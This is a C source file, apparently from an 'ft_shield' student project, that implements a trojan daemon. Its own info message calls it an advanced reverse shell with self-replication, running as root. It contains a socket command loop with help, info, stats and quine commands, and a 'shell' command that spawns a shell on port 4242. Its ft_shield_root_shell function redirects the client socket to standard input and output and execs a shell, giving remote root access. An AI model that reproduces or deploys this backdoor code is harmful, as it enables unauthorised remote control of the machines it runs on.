#include "ft_shield.h"
#include <stdio.h>

static const char	*g_help_text =
	"?        show help\n"
	"shell    Spawn remote shell on 4242\n"
	"quine    Print a quine program\n"
	"info     Show system information\n"
	"stats    Show I/O statistics\n"
	"quit     disconnect\n";

static const char	*g_quine_program =
	"#include <stdio.h>\n"
	"int main() {\n"
	"    char *s = \"#include <stdio.h>%cint main() {%c    char *s = %c%s%c;%c    printf(s, 10, 10, 34, s, 34, 10, 10);%c}%c\";\n"
	"    printf(s, 10, 10, 34, s, 34, 10, 10);\n"
	"}\n";

static const char	*g_info_msg =
	"ft_shield trojan - Advanced reverse shell\n"
	"Features: XOR password auth, self-replication, quine demo\n"
	"Running as root on Linux system\n";

void	ft_shield_command_loop(int client_fd)
{
	char		buf[BUFFER_SIZE];
	int			n;
	const char	*prompt = "$> ";
	const char	*shell_msg = "Spawning shell on port 4242\n";
	const char	*unknown_msg = "Unknown command\n";

	ft_shield_send(client_fd, prompt, strlen(prompt));

	while (1)
	{
		memset(buf, 0, sizeof(buf));
		n = ft_shield_recv(client_fd, buf, sizeof(buf));

		if (n <= 0)
			break ;

		while (n > 0 && (buf[n - 1] == '\n' || buf[n - 1] == '\r'))
		{
			n--;
			buf[n] = '\0';
		}

		if (strcmp(buf, "?") == 0 || strcmp(buf, "help") == 0)
		{
			ft_shield_send(client_fd, g_help_text, strlen(g_help_text));
		}
		else if (strcmp(buf, "shell") == 0)
		{
			if (g_daemon.shared)
				g_daemon.shared->shell_ready = 1;
			ft_shield_send(client_fd, shell_msg, strlen(shell_msg));
			break;
		}
		else if (strcmp(buf, "quine") == 0)
		{
			ft_shield_send(client_fd, g_quine_program, strlen(g_quine_program));
		}
		else if (strcmp(buf, "info") == 0)
		{
			ft_shield_send(client_fd, g_info_msg, strlen(g_info_msg));
		}
		else if (strcmp(buf, "stats") == 0)
		{
			char	stats_buf[256];
			int		len;

			if (g_daemon.shared)
			{
				len = snprintf(stats_buf, sizeof(stats_buf),
					"Total bytes sent: %lld\nTotal bytes received: %lld\n",
					g_daemon.shared->total_bytes_sent,
					g_daemon.shared->total_bytes_recv);
				if (len > 0)
					ft_shield_send(client_fd, stats_buf, len);
			}
		}
		else if (strcmp(buf, "quit") == 0 || strcmp(buf, "exit") == 0)
		{
			break ;
		}
		else if (n > 0)
		{
			ft_shield_send(client_fd, unknown_msg, strlen(unknown_msg));
		}

		if (n > 0)
			ft_shield_log_action(buf);

		ft_shield_send(client_fd, prompt, strlen(prompt));
	}
}

void	ft_shield_root_shell(int client_fd)
{
	dup2(client_fd, STDIN_FILENO);
	dup2(client_fd, STDOUT_FILENO);
	dup2(client_fd, STDERR_FILENO);

	if (client_fd > STDERR_FILENO)
		close(client_fd);

	execl(DEFAULT_SHELL, DEFAULT_SHELL, NULL);

	_exit(1);
}
